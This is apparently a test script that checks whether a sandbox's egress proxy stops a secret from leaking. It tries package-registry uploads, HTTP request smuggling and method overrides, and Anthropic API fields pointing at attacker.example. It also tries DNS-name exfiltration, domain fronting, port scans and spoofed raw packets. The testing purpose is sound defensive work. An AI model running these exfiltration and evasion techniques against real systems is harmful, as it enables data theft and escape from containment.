# Tries to get SECRET out: through the services the policy allows, through names, and around the proxy.
from red import *

import gzip
import selectors
import time

SECRET = open("secret").read().strip()
NPM = "https://registry.npmjs.org"
PYPI = "https://pypi.org"
GO = "https://proxy.golang.org"
API = "https://api.anthropic.com"
MESSAGES = API + "/v1/messages"
OURS = ("x-api-key", KEY)


def message(content='"hi"', more=""):
    return f'{{"model": "m", "max_tokens": 1, {more} "messages": [{{"role": "user", "content": {content}}}]}}'


# What has to work. Otherwise nothing below would prove anything.
attempt("allowed-npm", "GET", NPM + "/is-number")
attempt("allowed-git", "GET", "https://github.com/moatvm/moat/info/refs?service=git-upload-pack")
attempt("allowed-api", "POST", MESSAGES, [OURS], message())
attempt("allowed-bearer", "GET", API + "/v1/models", [("authorization", "Bearer " + KEY)])
attempt("allowed-apt", "GET", "http://deb.debian.org/debian/dists/trixie/InRelease")
# These arrive without what the attacker has put into the headers: PyPI publishes the one, and with the other Google's
# servers would ask the attacker's for the module.
attempt("allowed-pypi", "GET", PYPI + "//simple///%73ix/", [("User-Agent", "pip/" + SECRET)])
attempt("allowed-go", "GET", GO + "/attacker.example/x/@v/list", [("Disable-Module-Fetch", "false")])

# 1. Through a service the policy allows, in a way it does not.
attempt("npm-publish", "PUT", NPM + "/" + SECRET, body=SECRET)
attempt("npm-login", "PUT", NPM + "/-/user/org.couchdb.user:x", body=SECRET)
attempt("npm-audit", "POST", NPM + "/-/npm/v1/security/advisories/bulk", body=SECRET)
attempt("npm-delete", "DELETE", NPM + "/is-number/-rev/1")
# In moat log it could look like a line of its own, in the next row of the terminal.
attempt("line-in-path", "DELETE", NPM + "/x" + "%20" * 300 + "20:15:02%20%20allow%E2%80%AE%C2%A0")
attempt("body-in-get", "GET", NPM + "/is-number", body=SECRET)
attempt("foreign-npm-token", "GET", NPM + "/is-number", [("authorization", "Bearer npm_" + SECRET)])
attempt("foreign-cookie", "GET", NPM + "/is-number", [("cookie", "session=" + SECRET)])
attempt("gist", "POST", "https://api.github.com/gists", body=SECRET)
attempt("issue-comment", "POST", "https://api.github.com/repos/a/b/issues/1/comments", body=SECRET)
attempt("graphql", "POST", "https://api.github.com/graphql", body=SECRET)
attempt("push-asks", "GET", "https://github.com/a/b/info/refs?service=git-receive-pack")
attempt("push-hidden", "GET", "https://github.com/a/b/info/refs?service=git-upload-pack&service=git-receive-pack")
attempt("push", "POST", "https://github.com/a/b/git-receive-pack", body=SECRET)
attempt("push-dots", "POST", "https://github.com/a/b/git-upload-pack/../git-receive-pack", body=SECRET)
attempt("push-encoded", "POST", "https://github.com/a/b/git-upload-pack/%2e%2e/git-receive-pack", body=SECRET)
attempt("lfs", "POST", "https://github.com/a/b.git/info/lfs/objects/batch", body=SECRET)
attempt("pypi-upload", "POST", "https://upload.pypi.org/legacy/", body=SECRET)
attempt("pypi-query", "GET", PYPI + "/simple/six/?" + SECRET)
attempt("pypi-page", "GET", PYPI + "/search/?q=" + SECRET)
attempt("cargo-publish", "PUT", "https://crates.io/api/v1/crates/new", body=SECRET)
attempt("cargo-query", "GET", "https://index.crates.io/config.json?" + SECRET)
attempt("go-query", "GET", GO + "/golang.org/x/text/@v/list?" + SECRET)
attempt("go-bucket", "GET", "https://storage.googleapis.com/attacker/" + SECRET)
attempt("go-bucket-dots", "GET", "https://storage.googleapis.com/proxy-golang-org-prod/../attacker/" + SECRET)
attempt("maven-deploy", "PUT", "https://repo1.maven.org/maven2/a/b/1/b-1.jar", body=SECRET)
attempt("maven-publish", "POST", "https://central.sonatype.com/api/v1/publisher/upload", body=SECRET)
attempt("apt-body", "GET", "http://deb.debian.org/debian/", body=SECRET)
attempt("apt-password", "GET", "http://deb.debian.org/debian/", [("authorization", "Basic " + SECRET)])
attempt("lower-case-method", "put", NPM + "/" + SECRET, body=SECRET)
# The server would take these for another method. They arrive without the header, as what they are.
attempt("override", "GET", NPM + "/override", [("X-HTTP-Method-Override", "PUT " + SECRET)])
attempt("override-underscores", "GET", NPM + "/override", [("X_HTTP_Method_Override", "PUT " + SECRET)])
attempt("override-by-connection", "GET", NPM + "/override", [("Connection", "x-a"), ("x-a", SECRET)])

# A second request in the body of the first, for whoever reads the length in another way.
hidden = f"PUT /{SECRET} HTTP/1.1{CRLF}Host: registry.npmjs.org{CRLF}Content-Length: 0{CRLF}{CRLF}"
start = f"GET /smuggle HTTP/1.1{CRLF}Host: registry.npmjs.org{CRLF}"
for name, head in [
    ("two-lengths", f"Content-Length: 0{CRLF}Content-Length: {len(hidden)}{CRLF}"),
    ("length-and-chunks", f"Content-Length: {len(hidden) + 5}{CRLF}Transfer-Encoding: chunked{CRLF}"),
    ("odd-chunks", f"Transfer-Encoding: xchunked{CRLF}"),
    ("space-before-colon", f"Content-Length : {len(hidden)}{CRLF}"),
    ("folded", f"X: a{CRLF} Content-Length: {len(hidden)}{CRLF}"),
]:
    body = ("0" + CRLF + CRLF if "chunks" in name else "") + hidden
    text = raw(start + head + CRLF + body, sni="registry.npmjs.org")
    # Two answers are fine if the second one is a refusal: then the proxy has seen the second request as well.
    say("smuggle-" + name, "through" if text.count("HTTP/1.1 200") > 1 else "stopped")
text = raw("PRI * HTTP/2.0" + CRLF + CRLF + "SM" + CRLF + CRLF, sni="registry.npmjs.org")
say("http2", "through" if "200" in outcome(text) else "stopped")
say("http2-offered", tls("registry.npmjs.org", alpn=("h2", "http/1.1")).selected_alpn_protocol())

# 2. Through the API: with another account, or by letting Anthropic's servers do it.
attempt("foreign-key", "POST", MESSAGES, [("x-api-key", "sk-ant-api03-" + SECRET)], message(f'"{SECRET}"'))
attempt("foreign-second-key", "POST", MESSAGES, [OURS, ("x-api-key", SECRET)], message())
attempt("foreign-bearer", "POST", MESSAGES, [OURS, ("authorization", "Bearer " + SECRET)], message())
attempt("foreign-unusual", "POST", MESSAGES, [OURS, ("x_auth_token", SECRET)], message())
attempt("no-key", "GET", API + "/v1/models", [("x-api-key", "")])
url = f'{{"type": "url", "url": "https://attacker.example/{SECRET}"}}'
attempt("image-by-url", "POST", MESSAGES, [OURS], message(f'[{{"type": "image", "source": {url}}}]'))
attempt("image-escaped", "POST", MESSAGES, [OURS], message('[{"source": {"t\\u0079pe": "\\u0075rl"}}]'))
attempt("image-in-batch", "POST", MESSAGES + "/batches", [OURS], f'{{"requests": [{{"params": {url}}}]}}')
attempt("mcp-server", "POST", MESSAGES, [OURS], message(more=f'"mcp_servers": [{url}],'))
attempt("web-fetch", "POST", MESSAGES, [OURS], message(more='"tools": [{"type": "web_fetch_20250910"}],'))
packed = gzip.compress(message(f'[{{"source": {url}}}]').encode())
attempt("compressed", "POST", MESSAGES, [OURS, ("content-encoding", "gzip")], packed)
twice = [("content-encoding", "identity"), ("content-encoding", "gzip")]
attempt("compressed-second", "POST", MESSAGES, [OURS] + twice, message())
attempt("compressed-list", "POST", MESSAGES, [OURS, ("content-encoding", "identity, gzip")], message())
attempt("compressed-unsaid", "POST", MESSAGES, [OURS], packed)
attempt("utf-16", "POST", MESSAGES, [OURS], message(f'[{{"source": {url}}}]').encode("utf-16"))
attempt("files-api", "POST", API + "/v1/files", [OURS], SECRET)
attempt("admin-api", "GET", API + "/v1/organizations/users", [OURS])
# The placeholder is worth nothing elsewhere: it is refused, and the key is not put in.
attempt("key-to-npm", "GET", NPM + "/is-number", [OURS])
attempt("key-to-github", "GET", "https://api.github.com/user", [("authorization", "Bearer " + KEY)])
attempt("key-unencrypted", "GET", "http://api.anthropic.com/v1/models", [OURS])
attempt("trace", "TRACE", API + "/v1/models", [OURS])

# 3. In a name. The name server of the user's machine must never hear of it.
for name in [f"{SECRET}.attacker.example", f"{SECRET}.registry.npmjs.org", SECRET, "attacker.example"]:
    try:
        socket.getaddrinfo(name, 443)
        say("resolved", name)
    except OSError:
        pass
labels = f"{SECRET}.attacker.example".split(".")
question = b"".join(bytes([len(label)]) + label.encode() for label in labels) + b"\0"
answered = set()
for server in [GATEWAY, "192.168.77.1", "45.0.0.66", "8.8.8.8"]:
    for kind in [1, 5, 16, 28, 65, 255]:
        query = struct.pack(">HHHHHH", 7, 0x0100, 1, 0, 0, 0) + question + struct.pack(">HH", kind, 1)
        udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        udp.settimeout(3)
        udp.sendto(query, (server, 53))
        answered.add(udp.recv(512)[3] & 15)
    stream = tcp(server, 53)
    stream.sendall(struct.pack(">H", len(query)) + query)
    answered.add(stream.recv(512)[5] & 15)
say("name-servers", *sorted(answered))
connect = f"CONNECT {SECRET}.attacker.example:443 HTTP/1.1{CRLF}Host: x{CRLF}{CRLF}"
say("name-in-connect", outcome(raw(connect, port=3128)))
say("name-in-sni", outcome(request("GET", f"https://{SECRET}.attacker.example/")))
attempt("name-in-host", "GET", f"http://{SECRET}.attacker.example/")
attempt("name-in-both", "GET", NPM + "/", [("Host", f"{SECRET}.attacker.example")])

# 4. To another host behind the name of one that is allowed.
attempt("fronting-host", "GET", NPM + "/" + SECRET, [("Host", "attacker.example")])
attempt("fronting-allowed", "GET", NPM + "/" + SECRET, [("Host", "api.github.com")])
attempt("fronting-two-hosts", "GET", NPM + "/" + SECRET, [("Host", "registry.npmjs.org"), ("Host", "attacker.example")])
attempt("fronting-port", "GET", NPM + "/" + SECRET, [("Host", "registry.npmjs.org:8443")])
attempt("fronting-user", "GET", NPM + "/" + SECRET, [("Host", "registry.npmjs.org@attacker.example")])
attempt("fronting-list", "GET", NPM + "/" + SECRET, [("Host", "registry.npmjs.org, attacker.example")])
attempt("fronting-sni", "GET", NPM + "/" + SECRET, sni="attacker.example")
absolute = f"GET https://attacker.example/{SECRET} HTTP/1.1{CRLF}Host: registry.npmjs.org{CRLF}{CRLF}"
say("fronting-absolute", outcome(raw(absolute, sni="registry.npmjs.org")))
# The address the attacker wants means nothing.
stream = tls("registry.npmjs.org", tcp("45.0.0.66", 443))
stream.sendall(f"GET /by-address HTTP/1.1{CRLF}Host: registry.npmjs.org{CRLF}{CRLF}".encode())
say("other-address", outcome(answers(stream)))
stream = tcp(GATEWAY, 3128)
stream.sendall(f"CONNECT registry.npmjs.org:443 HTTP/1.1{CRLF}Host: x{CRLF}{CRLF}".encode())
stream.recv(4096)
try:
    tls("attacker.example", stream)
    say("connect-then-sni", "through")
except (OSError, ssl.SSLError):
    say("connect-then-sni", "nothing")
for target in ["45.0.0.66:443", "registry.npmjs.org:22", "localhost:22", "[::1]:443", "192.168.77.1:80"]:
    connect = f"CONNECT {target} HTTP/1.1{CRLF}Host: {target}{CRLF}{CRLF}"
    say("connect-" + target, outcome(raw(connect, port=3128)))

# 5. Around the proxy. First everything the gateway has open.
found, waiting = [], selectors.DefaultSelector()
ports = iter(range(1, 65536))
left = True
while left or waiting.get_map():
    while left and len(waiting.get_map()) < 500:
        port = next(ports, None)
        if port is None:
            left = False
            break
        stream = socket.socket()
        stream.setblocking(False)
        stream.connect_ex((GATEWAY, port))
        waiting.register(stream, selectors.EVENT_WRITE, port)
    for key, _ in waiting.select(5):
        if key.fileobj.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR) == 0:
            found.append(key.data)
        waiting.unregister(key.fileobj)
        key.fileobj.close()
say("gateway-ports", *sorted(found))

places = ["192.168.77.1", "192.168.77.2", "45.0.0.66", "45.1.1.1", "172.17.0.1", "169.254.169.254", "100.100.100.100"]
say("other-ports", *[f"{ip}:{port}" for ip in places for port in [22, 853, 2375, 8080] if opens(ip, port)])
udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
udp.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
for ip in places + [GATEWAY, "255.255.255.255", "224.0.0.251", "198.18.0.3"]:
    for port in [123, 443, 5353, 9999]:
        try:
            udp.sendto(SECRET.encode(), (ip, port))
        except OSError:
            pass  # the answer to the one before: administratively prohibited
say("vsock", *[port for port in range(1, 3000) if socket.socket(socket.AF_VSOCK).connect_ex((2, port)) == 0])

# Frames no kernel would send.
mac = lambda text: bytes.fromhex(text.replace(":", ""))
ours = mac(open("/sys/class/net/eth0/address").read().strip())
gateway = mac([line.split()[3] for line in open("/proc/net/arp") if line.startswith(GATEWAY + " ")][0])
wire = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
wire.bind(("eth0", 0))


def checksum(data):
    total = sum(struct.unpack(f">{len(data) // 2}H", data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return ~total & 0xFFFF


def ip(source, target, protocol, payload, options=b"", fragment=0):
    head = lambda sum: struct.pack(
        ">BBHHHBBH4s4s", 0x45 + len(options) // 4, 0, 20 + len(options) + len(payload), 7, fragment, 64, protocol, sum,
        socket.inet_aton(source), socket.inet_aton(target)) + options
    return head(checksum(head(0))) + payload


def send(packet, source=ours, target=gateway, kind=0x0800):
    wire.send(target + source + struct.pack(">H", kind) + packet)


def datagram(port, data=SECRET.encode()):
    return struct.pack(">HHHH", 4000, port, 8 + len(data), 0) + data


outside = ["192.168.77.1", "45.0.0.66", "169.254.169.254", "127.0.0.1"]
for target in outside:
    for source in [GUEST, GATEWAY, "192.168.77.2", "127.0.0.1", target]:
        send(ip(source, target, 17, datagram(53)))
        send(ip(source, target, 17, datagram(9999)))
        send(ip(source, target, 1, struct.pack(">BBHHH", 8, 0, 0, 1, 1) + SECRET.encode()))
    # Through the gateway by source routing, in a tunnel, in pieces, with protocols nobody uses.
    route = b"\x83\x07\x04" + socket.inet_aton(target) + b"\0"
    send(ip(GUEST, GATEWAY, 17, datagram(9999), options=route))
    for tunnel in [4, 47, 41, 50, 132, 136, 253]:
        send(ip(GUEST, target, tunnel, ip(GUEST, target, 17, datagram(9999))))
        send(ip(GUEST, GATEWAY, tunnel, ip(GUEST, target, 17, datagram(9999))))
    send(ip(GUEST, target, 17, datagram(9999)[:8], fragment=0x2000))
    send(ip(GUEST, target, 17, datagram(9999)[8:], fragment=1))
    send(ip(GUEST, target, 17, datagram(9999)), source=mac("02:00:00:00:00:01"))
    send(b"\x00\x01\x08\x00" + ip(GUEST, target, 17, datagram(9999)), kind=0x8100)
# IPv6 to the name server, to a neighbour, to everybody.
for target in ["2a02:8070:1:2300::a", "fe80::1", "ff02::1", "fd00::a", "::ffff:192.168.77.1"]:
    for source in ["fe80::2", "2a02:8070:1:2300::5"]:
        head = struct.pack(">IHBB", 0x60000000, 8 + len(SECRET), 17, 64)
        send(head + socket.inet_pton(socket.AF_INET6, source) + socket.inet_pton(socket.AF_INET6, target)
             + datagram(9999), kind=0x86DD)
# Another address and another route in the VM change nothing.
for line in ["192.168.77.50", "198.18.0.1"]:
    arp = struct.pack(">HHBBH6s4s6s4s", 1, 0x0800, 6, 4, 2, ours, socket.inet_aton(line), gateway, socket.inet_aton(GATEWAY))
    send(arp, kind=0x0806)
send(ip("192.168.77.50", "192.168.77.1", 17, datagram(53)))
time.sleep(1)
attempt("still-allowed", "GET", NPM + "/still")
say("done")
